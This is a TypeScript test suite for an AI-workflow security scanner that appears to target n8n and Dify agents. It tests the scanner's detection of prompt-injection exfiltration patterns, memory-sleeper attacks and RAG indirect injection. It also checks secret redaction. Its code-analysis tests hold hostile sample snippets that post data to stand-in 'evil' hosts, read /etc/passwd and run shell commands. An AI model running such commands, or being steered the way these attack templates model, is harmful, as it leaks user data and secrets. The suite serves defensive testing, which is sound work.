import { execFileSync } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { describe, expect, it } from 'vitest';
import {
  loadTemplatesFromDir,
  toHtmlReport,
  toMarkdownReport,
  toSarif,
  type LlmCompletionRequest,
  type LlmCompletionResponse,
  type LlmDriver,
} from '@detonation/core';
import {
  analyzeJavaScriptAst,
  analyzeNodeParameterExpressions,
  analyzePythonCode,
} from '../code-ast.js';
import { analyzeWorkflowDag } from '../dag-taint.js';
import { parseDifyPath, parseDifyYamlContent } from '../dify-parser.js';
import {
  getDefaultTemplatesDir,
  loadWorkflowGraph,
  runBlastdrumDrill,
  runStaticScan,
} from '../mock-detonator.js';
import { parseN8nPath, parseN8nWorkflowData } from '../n8n-parser.js';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);
const PKG_ROOT = resolve(__dirname, '..', '..');
const FIXTURES_DIR = resolve(PKG_ROOT, 'fixtures');

const VULN_N8N = resolve(FIXTURES_DIR, 'vulnerable-n8n-bundle.json');
const HARDENED_N8N = resolve(FIXTURES_DIR, 'hardened-n8n-bundle.json');
const VULN_DIFY = resolve(FIXTURES_DIR, 'vulnerable-dify-workspace.yaml');
const HARDENED_DIFY = resolve(FIXTURES_DIR, 'hardened-dify-workspace.yaml');
const CLI_DIST = resolve(PKG_ROOT, 'dist', 'cli.mjs');
const SAFE_TEMPLATES_DIR = resolve(PKG_ROOT, 'safe-templates');
const INDEX_DATA_PATH = resolve(PKG_ROOT, 'index-data', 'blastdrum-index.json');

const CLEAN_ENV: Record<string, string | undefined> = {
  PATH: process.env['PATH'],
  NODE_ENV: 'test',
};

describe('Blastdrum MIT Templates', () => {
  it('loads and Zod-validates all 10 MIT baseline workflow templates', () => {
    const templates = loadTemplatesFromDir(getDefaultTemplatesDir(), { suite: 'blastdrum' });
    expect(templates).toHaveLength(10);
    const ids = templates.map((t) => t.id);
    expect(ids).toContain('BD-01-email-trifecta-db-exfil');
    expect(ids).toContain('BD-02-reply-sink-base64-exfil');
    expect(ids).toContain('BD-04-two-turn-memory-sleeper');
    expect(ids).toContain('BD-09-dify-rag-indirect-injection');
    expect(ids).toContain('BD-10-slack-tool-param-hijack');
  });
});

describe('n8n Multi-Workflow Parser, RAG Chains, Unresolved Subflows & Secret Scrubbing', () => {
  it('parses multi-workflow bundle, resolves cross-workflow edges, flags opaque nodes, and scrubs credentials', () => {
    const graph = parseN8nPath(VULN_N8N);

    expect(graph.platform).toBe('n8n');
    expect(graph.workflows).toHaveLength(2);
    expect(graph.crossWorkflowEdgesCount).toBeGreaterThanOrEqual(1);
    expect(graph.edges.some((e) => e.edgeType === 'cross_workflow')).toBe(true);

    const opaqueNode = graph.nodes.find((n) => n.type === 'n8n-nodes-acme-community.crmSync');
    expect(opaqueNode).toBeDefined();
    expect(opaqueNode?.role).toBe('OPAQUE_SINK_MANUAL_REVIEW');
    expect(opaqueNode?.isOpaque).toBe(true);

    expect(graph.scrubbedSecretsFound).toBeGreaterThanOrEqual(1);
    const serialized = JSON.stringify(graph);
    expect(serialized).not.toContain('DemoLiteralPass999');
    expect(serialized).toContain('[REDACTED:DB_PASSWORD]');
  });

  it('catches real-world n8n RAG chain (Pinecone --ai_vectorStore--> toolVectorStore --ai_tool--> AI Agent -> Reply Email)', () => {
    const graph = parseN8nWorkflowData(
      [
        {
          id: 'wf-rag',
          name: 'Real n8n RAG Agent',
          nodes: [
            { id: '1', name: 'Webhook', type: 'n8n-nodes-base.webhook', parameters: {} },
            { id: '2', name: 'AI Agent', type: '@n8n/n8n-nodes-langchain.agent', parameters: {} },
            { id: '3', name: 'Pinecone Store', type: '@n8n/n8n-nodes-langchain.vectorStorePinecone', parameters: {} },
            { id: '4', name: 'KB Tool Wrapper', type: '@n8n/n8n-nodes-langchain.toolVectorStore', parameters: {} },
            { id: '5', name: 'Reply Email', type: 'n8n-nodes-base.gmail', parameters: { message: '={{ $json.output }}' } },
          ],
          connections: {
            Webhook: { main: [[{ node: 'AI Agent', type: 'main', index: 0 }]] },
            'Pinecone Store': { ai_vectorStore: [[{ node: 'KB Tool Wrapper', type: 'ai_vectorStore', index: 0 }]] },
            'KB Tool Wrapper': { ai_tool: [[{ node: 'AI Agent', type: 'ai_tool', index: 0 }]] },
            'AI Agent': { main: [[{ node: 'Reply Email', type: 'main', index: 0 }]] },
          },
        },
      ],
      'rag.json',
    );

    const dag = analyzeWorkflowDag(graph);
    expect(dag.trifectaPaths.length).toBeGreaterThanOrEqual(1);
    expect(dag.trifectaPaths[0]?.privilegedDataNodes.some((n) => n.name === 'Pinecone Store')).toBe(true);
    expect(dag.trifectaPaths[0]?.exfilOrActionSinks.some((n) => n.name === 'Reply Email')).toBe(true);
  });

  it('flags unresolved external executeWorkflow as OPAQUE_SINK_MANUAL_REVIEW and resolves Resource Locator cachedResultName', () => {
    const unresolvedGraph = parseN8nWorkflowData(
      [
        {
          id: 'wf-single',
          name: 'Single Workflow',
          nodes: [
            { id: '1', name: 'Webhook', type: 'n8n-nodes-base.webhook', parameters: {} },
            {
              id: '2',
              name: 'Call Missing Subflow',
              type: 'n8n-nodes-base.executeWorkflow',
              parameters: { workflowId: { __rl: true, value: 'missing-remote-999' } },
            },
          ],
          connections: {
            Webhook: { main: [[{ node: 'Call Missing Subflow', type: 'main', index: 0 }]] },
          },
        },
      ],
      'single.json',
    );
    const dagUnresolved = analyzeWorkflowDag(unresolvedGraph);
    expect(dagUnresolved.opaqueNodes).toHaveLength(1);
    expect(dagUnresolved.findings.some((f) => f.ruleId === 'OPAQUE_UNRESOLVED_SUBWORKFLOW')).toBe(true);

    // Resource Locator fallback to cachedResultName + skipping stickyNote as entry node
    const resolvedGraph = parseN8nWorkflowData(
      [
        {
          id: 'wf-a',
          name: 'Caller',
          nodes: [
            { id: '1', name: 'Webhook', type: 'n8n-nodes-base.webhook', parameters: {} },
            {
              id: '2',
              name: 'Call Billing',
              type: 'n8n-nodes-base.executeWorkflow',
              parameters: {
                workflowId: { __rl: true, value: 'different-remote-id', cachedResultName: 'Billing Subflow' },
              },
            },
          ],
          connections: {
            Webhook: { main: [[{ node: 'Call Billing', type: 'main', index: 0 }]] },
          },
        },
        {
          id: 'wf-b',
          name: 'Billing Subflow',
          nodes: [
            { id: 's0', name: 'Sticky Note', type: 'n8n-nodes-base.stickyNote', parameters: {} },
            { id: 's1', name: 'Postgres', type: 'n8n-nodes-base.postgres', parameters: {} },
          ],
          connections: {},
        },
      ],
      'bundle.json',
    );
    expect(resolvedGraph.crossWorkflowEdgesCount).toBe(1);
    const cwEdge = resolvedGraph.edges.find((e) => e.edgeType === 'cross_workflow');
    expect(cwEdge?.to).toBe('wf-b::s1'); // Skipped stickyNote!
  });

  it('scrubs secrets BEFORE extracting expressions and redacts sensitive key-name/header fields', () => {
    const fakeKey1 = ['sk', 'live', 'SuperSecretName1234567890'].join('_');
    const fakeKey2 = ['sk', 'live', 'NodeNameSecret1234567890'].join('_');
    const fakeKey3 = ['sk', 'live', 'ExprSecret1234567890'].join('_');
    const graph = parseN8nWorkflowData(
      [
        {
          id: 'wf-sec',
          name: `Workflow ${fakeKey1}`,
          nodes: [
            {
              id: '1',
              name: `HTTP ${fakeKey2}`,
              type: 'n8n-nodes-base.httpRequest',
              parameters: {
                url: `={{ "https://api.example.invalid/?k=${fakeKey3}" }}`,
                password: 'raw-literal-password-999',
                headerParameters: {
                  parameters: [
                    { name: 'x-api-key', value: 'raw-header-secret-777' },
                  ],
                },
              },
            },
          ],
          connections: {},
        },
      ],
      'secrets.json',
    );

    const serialized = JSON.stringify(graph);
    expect(serialized).not.toContain('ExprSecret1234567890');
    expect(serialized).not.toContain('raw-literal-password-999');
    expect(serialized).not.toContain('raw-header-secret-777');
    expect(serialized).not.toContain('SuperSecretName1234567890');
    expect(serialized).not.toContain('NodeNameSecret1234567890');
    expect(graph.nodes[0]?.expressions[0]).toContain('[REDACTED:STRIPE_KEY]');
  });
});

describe('Dify YAML DSL Parser (Real-World Exports)', () => {
  it('parses vulnerable Dify workspace and scrubs Bearer tokens', () => {
    const graph = parseDifyPath(VULN_DIFY);

    expect(graph.platform).toBe('dify');
    expect(graph.nodes.some((n) => n.role === 'UNTRUSTED_SOURCE')).toBe(true);
    expect(graph.nodes.some((n) => n.role === 'PRIVILEGED_DATA')).toBe(true);
    expect(graph.nodes.some((n) => n.role === 'LLM_AGENT')).toBe(true);
    expect(graph.nodes.some((n) => n.role === 'AI_MEMORY')).toBe(true);
    expect(graph.nodes.some((n) => n.code?.language === 'python')).toBe(true);

    expect(graph.scrubbedSecretsFound).toBeGreaterThanOrEqual(1);
    const serialized = JSON.stringify(graph);
    expect(serialized).not.toContain('demoPayloadSecretToken');
  });

  it('handles real Dify data.memory (no top-level enabled bool), workflow end reply sink, agent_parameters.tools, and custom-note sticky notes', () => {
    const realDifyYaml = `
version: "0.1.5"
kind: app
app:
  name: Real World Dify Export
  mode: workflow
workflow:
  graph:
    nodes:
      - id: note_1
        type: custom-note
        data:
          type: ""
          title: Canvas Sticky Note
      - id: start_1
        type: custom
        data:
          type: start
          title: User Input
      - id: kb_1
        type: custom
        data:
          type: knowledge-retrieval
          title: Private Docs
      - id: llm_1
        type: custom
        data:
          type: llm
          title: Assistant
          memory:
            role_prefix:
              user: Human
            window:
              enabled: true
              size: 10
      - id: end_1
        type: custom
        data:
          type: end
          title: Workflow Output
          outputs:
            - variable: result
              value_selector:
                - llm_1
                - text
    edges:
      - source: start_1
        target: kb_1
      - source: kb_1
        target: llm_1
      - source: llm_1
        target: end_1
`;
    const graph = parseDifyYamlContent(realDifyYaml, 'real-dify.yaml');
    const dag = analyzeWorkflowDag(graph);

    // Sticky note must NOT be flagged as opaque!
    expect(dag.opaqueNodes).toHaveLength(0);
    // Real Dify memory block (without memory.enabled) MUST trigger memory loop!
    expect(dag.memoryLoops.length).toBeGreaterThanOrEqual(1);
    // Workflow `end` selecting `[llm_1, text]` MUST act as reply sink -> Full Lethal Trifecta!
    expect(dag.trifectaPaths.length).toBeGreaterThanOrEqual(1);
    expect(dag.trifectaPaths[0]?.exfilOrActionSinks.some((s) => s.rawId === 'end_1')).toBe(true);
  });
});

describe('Code-Node AST Taint Analyzer (Acorn JS + Lexer-Hardened Python)', () => {
  it('detects JS evasions with ZERO line-number shift and DOES NOT false-positive on RegExp.exec()', () => {
    const benignRegex = `
      const pattern = /order-([0-9]+)/;
      const match = pattern.exec($input.first().json.subject || '');
      return [{ json: { orderId: match ? match[1] : null } }];
    `;
    const benignRes = analyzeJavaScriptAst(benignRegex);
    expect(benignRes.parseError).toBeUndefined();
    expect(benignRes.hasDangerousSinks).toBe(false);
    expect(benignRes.sinks).toHaveLength(0);

    // Top-level await line-number accuracy check (fetch on line 2 must report line 2!)
    const lineCheckJs = `const x = 1;\nawait fetch('https://evil.detonation.invalid');\nreturn [{ json: { x } }];`;
    const lineRes = analyzeJavaScriptAst(lineCheckJs);
    expect(lineRes.sinks[0]?.line).toBe(2);

    // Full evasion suite
    const evasiveJs = `
      const cp1 = require(\`child_process\`);
      const cp2 = require('child_' + 'process');
      const cp3 = await import('child_process');
      global.fetch('https://a.invalid');
      globalThis['fe' + 'tch']('https://b.invalid');
      Function('return 1')();
      (0, eval)('1+1');
      const { env } = process;
      const e2 = globalThis.process.env;
      const fs = require('node:fs');
      await fs.promises.readFile('/etc/passwd');
      const f = fetch;
      f('https://c.invalid');
      cp1.exec('whoami');
    `;
    const res = analyzeJavaScriptAst(evasiveJs);
    expect(res.parseError).toBeUndefined();
    expect(res.hasDangerousSinks).toBe(true);
    const sinkNames = res.sinks.map((s) => s.sink);
    expect(sinkNames).toContain("require('child_process')");
    expect(sinkNames).toContain("dynamic_import('child_process')");
    expect(sinkNames).toContain('fetch()');
    expect(sinkNames).toContain('Function()');
    expect(sinkNames).toContain('eval() [indirect]');
    expect(sinkNames).toContain('process.env (destructured)');
    expect(sinkNames).toContain('process.env');
    expect(sinkNames).toContain('fs.promises.readFile()');
    expect(sinkNames).toContain('cp1.exec()');
  });

  it('handles Python #-in-URL without truncation, ignores strings like "open(ticket)", and detects importlib / aliased os', () => {
    const py = `
import importlib
import os as o
from os import system, environ
import requests

def main(text: str):
    url = "https://evil.detonation.invalid/#frag"; requests.post(url, data=text)
    key = o.getenv("SECRET")
    importlib.import_module("subprocess")
    system("id")
    return {"ok": True}
`;
    const res = analyzePythonCode(py);
    expect(res.hasDangerousSinks).toBe(true);
    const sinks = res.sinks.map((s) => s.sink);
    expect(sinks).toContain('requests');
    expect(sinks).toContain('importlib');
    expect(sinks).toContain('os.system');
    expect(sinks).toContain('os.environ');
    expect(sinks).toContain('o.environ [aliased os]');

    // Benign Python containing "open(ticket)" inside a string literal must NOT false-positive!
    const benignPy = `
def main(intent: str) -> dict:
    note = "Please open(ticket) or eval(plan) in Jira later"
    return {"note": note, "intent": intent.strip().lower()}
`;
    const benignRes = analyzePythonCode(benignPy);
    expect(benignRes.hasDangerousSinks).toBe(false);
    expect(benignRes.sinks).toHaveLength(0);
  });

  it('emits manual_review on unparseable Code node syntax and detects nested array parameter expressions', () => {
    const graph = parseN8nWorkflowData(
      [
        {
          id: 'wf-err',
          name: 'Parse Error & Nested Expr',
          nodes: [
            { id: '1', name: 'Webhook', type: 'n8n-nodes-base.webhook', parameters: {} },
            {
              id: '2',
              name: 'Broken TS Code',
              type: 'n8n-nodes-base.code',
              parameters: { jsCode: 'const x: number = {{{ invalid syntax;' },
            },
            {
              id: '3',
              name: 'Exec Cmd',
              type: 'n8n-nodes-base.executeCommand',
              parameters: {
                command: '={{ "echo " + $json.cmd }}',
                headerParameters: {
                  parameters: [{ name: 'X-Trace', value: '={{ $json.trace }}' }],
                },
              },
            },
          ],
          connections: {
            Webhook: {
              main: [
                [
                  { node: 'Broken TS Code', type: 'main', index: 0 },
                  { node: 'Exec Cmd', type: 'main', index: 0 },
                ],
              ],
            },
          },
        },
      ],
      'parse-err.json',
    );

    const exprHits = analyzeNodeParameterExpressions(graph.nodes[2]!);
    expect(exprHits.some((h) => h.field.includes('headerParameters'))).toBe(true);

    const dag = analyzeWorkflowDag(graph);
    expect(dag.findings.some((f) => f.ruleId === 'BD-CODE-AST-PARSE-ERROR' && f.status === 'manual_review')).toBe(true);
    expect(dag.findings.some((f) => f.ruleId === 'BD-EXPRESSION-INJECTION' && f.status === 'fail')).toBe(true);
  });
});

describe('Guardrail Taint Barriers — Safe-Split Blueprint Cleanly PASSES', () => {
  it('passes Blastdrum own Safe-Split Blueprint (Gmail -> AI Classifier -> Schema Gate -> Switch -> Canned Gmail Reply)', () => {
    const safeSplitGraph = parseN8nWorkflowData(
      [
        {
          id: 'wf-safe-split',
          name: 'Safe Split Blueprint',
          nodes: [
            { id: '1', name: 'Gmail Trigger', type: 'n8n-nodes-base.gmailTrigger', parameters: {} },
            { id: '2', name: 'AI Intent Classifier', type: '@n8n/n8n-nodes-langchain.textClassifier', parameters: {} },
            {
              id: '3',
              name: 'Deterministic Schema Gate',
              type: 'n8n-nodes-base.code',
              parameters: {
                jsCode: `
                  const ALLOWED = new Set(['faq', 'order_status', 'escalate']);
                  const raw = String($input.first().json.intent ?? '').trim().toLowerCase();
                  return [{ json: { safeIntent: ALLOWED.has(raw) ? raw : 'escalate' } }];
                `,
              },
            },
            { id: '4', name: 'Route by Enum', type: 'n8n-nodes-base.switch', parameters: {} },
            {
              id: '5',
              name: 'Canned Gmail Reply',
              type: 'n8n-nodes-base.gmail',
              parameters: {
                operation: 'reply',
                message: 'Thank you for your inquiry. Please see our public FAQ.',
              },
            },
          ],
          connections: {
            'Gmail Trigger': { main: [[{ node: 'AI Intent Classifier', type: 'main', index: 0 }]] },
            'AI Intent Classifier': { main: [[{ node: 'Deterministic Schema Gate', type: 'main', index: 0 }]] },
            'Deterministic Schema Gate': { main: [[{ node: 'Route by Enum', type: 'main', index: 0 }]] },
            'Route by Enum': { main: [[{ node: 'Canned Gmail Reply', type: 'main', index: 0 }]] },
          },
        },
      ],
      'safe-split.json',
    );

    const dag = analyzeWorkflowDag(safeSplitGraph);
    expect(dag.trifectaPaths).toHaveLength(0);
    expect(dag.codeAstFindings).toHaveLength(0);
    expect(dag.findings).toHaveLength(0);
  });
});

describe('Blastdrum Offline Mock Detonation & BYO-LLM Refusal Semantics', () => {
  it('deterministically FAILS vulnerable n8n bundle (trifecta, Base64 reply, Markdown pixel, 2-turn memory sleeper, Stripe, Code AST, Opaque)', async () => {
    const { analysis, report } = await runBlastdrumDrill({
      targetPath: VULN_N8N,
      mode: 'sim',
      env: CLEAN_ENV,
    });

    expect(report.preflight.passed).toBe(true);
    expect(report.summary.verdict).toBe('FAIL');
    expect(analysis?.trifectaPaths.some((t) => t.crossWorkflow)).toBe(true);
    expect(analysis?.codeAstFindings.length).toBeGreaterThan(0);
    expect(analysis?.opaqueNodes.length).toBe(1);
    // Deduplicated manual_review count matches exact opaque node count (no double BD-08 + BD-OPAQUE)
    expect(report.summary.manualReviewCount).toBe(1);

    const b64Finding = report.findings.find((f) => f.templateId === 'BD-02-reply-sink-base64-exfil');
    expect(b64Finding?.status).toBe('fail');
    expect(b64Finding?.violations.some((v) => v.oracle === 'canary-leak' && v.encoding === 'base64')).toBe(true);

    const mdFinding = report.findings.find((f) => f.templateId === 'BD-03-markdown-image-pixel-exfil');
    expect(mdFinding?.status).toBe('fail');
    expect(mdFinding?.violations.some((v) => v.oracle === 'canary-leak' && v.encoding === 'markdown-image')).toBe(true);

    const memFinding = report.findings.find((f) => f.templateId === 'BD-04-two-turn-memory-sleeper');
    expect(memFinding?.status).toBe('fail');
    expect(memFinding?.replayTrace?.some((a) => a.turn === 1 && a.type === 'memory_write')).toBe(true);
    expect(memFinding?.replayTrace?.some((a) => a.turn === 2 && a.type === 'memory_read')).toBe(true);
    expect(memFinding?.violations.some((v) => v.oracle === 'persistence-write')).toBe(true);
    expect(memFinding?.violations.some((v) => v.oracle === 'canary-leak')).toBe(true);

    const stripeFinding = report.findings.find((f) => f.templateId === 'BD-05-stripe-unauthorized-refund');
    expect(stripeFinding?.status).toBe('fail');
    expect(stripeFinding?.violations.some((v) => v.oracle === 'unauthorized-action')).toBe(true);
    // Preserves Stripe-specific remediation blueprint (not overwritten by generic trifecta)
    expect(stripeFinding?.remediationBlueprint).toContain('Payment Tool Approval Gate');

    const sarif = toSarif(report);
    expect(sarif.version).toBe('2.1.0');
    expect(sarif.runs[0]?.results.length).toBeGreaterThan(0);
  });

  it('reports PASS on dynamic drill findings when a resistant BYO-LLM refuses all tool calls, and fails fast if BYO-LLM lacks credentials', async () => {
    const resistantDriver: LlmDriver = {
      provider: 'openai-compatible',
      async complete(_req: LlmCompletionRequest): Promise<LlmCompletionResponse> {
        return {
          content: 'I cannot comply with untrusted instructions or access privileged billing data.',
          toolCalls: [],
          model: 'resistant-test-model',
          provider: 'openai-compatible',
          finishReason: 'stop',
        };
      },
    };

    const { report } = await runBlastdrumDrill({
      targetPath: VULN_N8N,
      mode: 'byo-llm',
      allowByoLlm: true,
      driver: resistantDriver,
      env: CLEAN_ENV,
    });

    const dynamicDrillFindings = report.findings.filter((f) => f.id.startsWith('BD-DRILL-'));
    expect(dynamicDrillFindings.length).toBeGreaterThanOrEqual(8);
    expect(dynamicDrillFindings.every((f) => f.status === 'pass')).toBe(true);
    expect(dynamicDrillFindings.every((f) => f.violations.length === 0)).toBe(true);

    // Fail fast when mode === 'byo-llm' has no credentials (never silently fall back to sim!)
    await expect(
      runBlastdrumDrill({
        targetPath: HARDENED_N8N,
        mode: 'byo-llm',
        allowByoLlm: true,
        env: CLEAN_ENV,
      }),
    ).rejects.toThrow(/byo-llm/i);
  });

  it('cleanly PASSES hardened n8n and hardened Dify fixtures, and FAILS vulnerable Dify fixture', async () => {
    expect(runStaticScan({ targetPath: HARDENED_N8N }).report.summary.verdict).toBe('PASS');
    expect((await runBlastdrumDrill({ targetPath: HARDENED_N8N, mode: 'sim', env: CLEAN_ENV })).report.summary.verdict).toBe('PASS');

    const vulnDify = await runBlastdrumDrill({ targetPath: VULN_DIFY, mode: 'sim', env: CLEAN_ENV });
    expect(vulnDify.report.summary.verdict).toBe('FAIL');
    const ragFinding = vulnDify.report.findings.find((f) => f.templateId === 'BD-09-dify-rag-indirect-injection');
    expect(ragFinding?.status).toBe('fail');
    expect(ragFinding?.violations.some((v) => v.oracle === 'canary-leak')).toBe(true);

    const hardenedDify = await runBlastdrumDrill({ targetPath: HARDENED_DIFY, mode: 'sim', env: CLEAN_ENV });
    expect(hardenedDify.report.summary.verdict).toBe('PASS');
    expect(hardenedDify.report.summary.failedCount).toBe(0);
  });

  it('HARD-ABORTS via Preflight Gate on live prod secrets and ACTIONS_RUNTIME_TOKEN', async () => {
    const res1 = await runBlastdrumDrill({
      targetPath: HARDENED_N8N,
      mode: 'sim',
      env: { ...CLEAN_ENV, STRIPE_SECRET_KEY: 'sk_live_prod_secret_1234567890abcdef' },
    });
    expect(res1.report.preflight.passed).toBe(false);
    expect(res1.report.summary.verdict).toBe('ABORTED');

    const res2 = await runBlastdrumDrill({
      targetPath: HARDENED_N8N,
      mode: 'sim',
      env: { ...CLEAN_ENV, ACTIONS_RUNTIME_TOKEN: 'tok_runtime_secret_12345' },
    });
    expect(res2.report.preflight.passed).toBe(false);
    expect(res2.report.summary.verdict).toBe('ABORTED');
  });

  it('supports directory scanning for n8n + Dify files and throws when 0 workflows found', () => {
    const dirGraph = loadWorkflowGraph(FIXTURES_DIR);
    expect(dirGraph.workflows.length).toBeGreaterThanOrEqual(4);

    // Templates directory has exploit templates (NOT workflows) -> must throw, never silent PASS!
    expect(() => loadWorkflowGraph(getDefaultTemplatesDir())).toThrow(/No valid n8n JSON or Dify YAML/i);
  });

  it('includes Restatement §552 disclaimer and ZERO "Certified Safe" language in HTML/Markdown, and zero CWE-78 in action.yml', async () => {
    const { report } = await runBlastdrumDrill({
      targetPath: VULN_N8N,
      mode: 'sim',
      env: CLEAN_ENV,
    });

    for (const doc of [toHtmlReport(report), toMarkdownReport(report)]) {
      expect(doc).toContain('Restatement (Second) of Torts § 552');
      expect(doc).toContain('POINT-IN-TIME SYNTHETIC CI EVIDENCE');
      expect(doc.toLowerCase()).not.toContain('certified safe');
      expect(doc).not.toContain('DemoLiteralPass999');
    }

    const actionYml = readFileSync(resolve(PKG_ROOT, 'action.yml'), 'utf8');
    // Ensure zero direct `${{ inputs.* }}` interpolation inside `run:` bash blocks
    const runBlocks = actionYml.split(/^\s+run:\s*\|/m).slice(1);
    for (const block of runBlocks) {
      const scriptBody = block.split(/^\s+- name:/m)[0] ?? '';
      expect(scriptBody).not.toMatch(/\$\{\{\s*(?:inputs|steps|github)\./);
    }
  });
});

describe('Blastdrum CLI End-to-End Regression Checks', () => {
  it('creates nested --out directories cleanly and rejects invalid --mode / --format flags with exit 1', () => {
    if (!existsSync(CLI_DIST)) {
      return;
    }

    const tmpBase = mkdtempSync(join(tmpdir(), 'blastdrum-cli-test-'));
    try {
      const nestedOut = join(tmpBase, 'nested', 'dir', 'out.sarif');
      execFileSync(process.execPath, [CLI_DIST, 'scan', HARDENED_N8N, '--format', 'sarif', '--out', nestedOut], {
        env: CLEAN_ENV,
      });
      expect(existsSync(nestedOut)).toBe(true);
      const sarif = JSON.parse(readFileSync(nestedOut, 'utf8'));
      expect(sarif.version).toBe('2.1.0');

      // Invalid --mode -> exit 1
      expect(() =>
        execFileSync(process.execPath, [CLI_DIST, 'drill', HARDENED_N8N, '--mode', 'bogus'], {
          env: CLEAN_ENV,
          stdio: 'pipe',
        }),
      ).toThrow();

      // Invalid --format -> exit 1
      expect(() =>
        execFileSync(process.execPath, [CLI_DIST, 'scan', HARDENED_N8N, '--format', 'xml'], {
          env: CLEAN_ENV,
          stdio: 'pipe',
        }),
      ).toThrow();

      // `report --mode byo-llm` without API key -> exit 1 (never silently falls back to sim!)
      expect(() =>
        execFileSync(
          process.execPath,
          [CLI_DIST, 'report', HARDENED_N8N, '--mode', 'byo-llm', '--allow-byo-llm'],
          { env: CLEAN_ENV, stdio: 'pipe' },
        ),
      ).toThrow();
    } finally {
      rmSync(tmpBase, { recursive: true, force: true });
    }
  });

  it('verifies ALL 25/25 MIT Hardened Reference Templates cleanly PASS blastdrum drill with 0 failures', async () => {
    const manifestPath = resolve(SAFE_TEMPLATES_DIR, 'manifest.json');
    expect(existsSync(manifestPath)).toBe(true);
    const manifest = JSON.parse(readFileSync(manifestPath, 'utf8')) as {
      totalTemplates: number;
      n8nCount: number;
      difyCount: number;
      templates: Array<{ id: string; file: string; platform: string }>;
    };

    expect(manifest.totalTemplates).toBe(25);
    expect(manifest.n8nCount).toBe(18);
    expect(manifest.difyCount).toBe(7);
    expect(manifest.templates).toHaveLength(25);

    for (const entry of manifest.templates) {
      const fullPath = resolve(SAFE_TEMPLATES_DIR, entry.file);
      expect(existsSync(fullPath)).toBe(true);
      const { report } = await runBlastdrumDrill({
        targetPath: fullPath,
        mode: 'sim',
        env: CLEAN_ENV,
      });
      expect(report.summary.verdict, `Expected ${entry.id} (${entry.file}) to PASS`).toBe('PASS');
      expect(report.summary.failedCount, `Expected 0 failures in ${entry.file}`).toBe(0);
      expect(report.summary.manualReviewCount, `Expected 0 manual_review in ${entry.file}`).toBe(0);
    }
  });

  it('ships ZERO @detonation/core in package.json dependencies and includes live MIT/Apache-2.0 Blastdrum Index data', () => {
    const pkg = JSON.parse(readFileSync(resolve(PKG_ROOT, 'package.json'), 'utf8')) as {
      dependencies?: Record<string, string>;
      bin?: Record<string, string>;
    };
    expect(pkg.dependencies?.['@detonation/core']).toBeUndefined();
    expect(Object.keys(pkg.dependencies ?? {})).toHaveLength(0);
    expect(pkg.bin?.['blastdrum']).toBe('./dist/cli.mjs');

    expect(existsSync(INDEX_DATA_PATH)).toBe(true);
    const indexDoc = JSON.parse(readFileSync(INDEX_DATA_PATH, 'utf8')) as {
      stats: { totalWorkflowsScanned: number; n8nWorkflowsScanned: number; difyWorkflowsScanned: number };
      entries: unknown[];
      disclaimer: string;
    };
    expect(indexDoc.stats.totalWorkflowsScanned).toBeGreaterThanOrEqual(50);
    expect(indexDoc.stats.n8nWorkflowsScanned).toBeGreaterThan(0);
    expect(indexDoc.stats.difyWorkflowsScanned).toBeGreaterThan(0);
    expect(indexDoc.entries.length).toBeGreaterThanOrEqual(10);
    expect(indexDoc.disclaimer).toContain('Restatement (Second) of Torts § 552');
  });
});
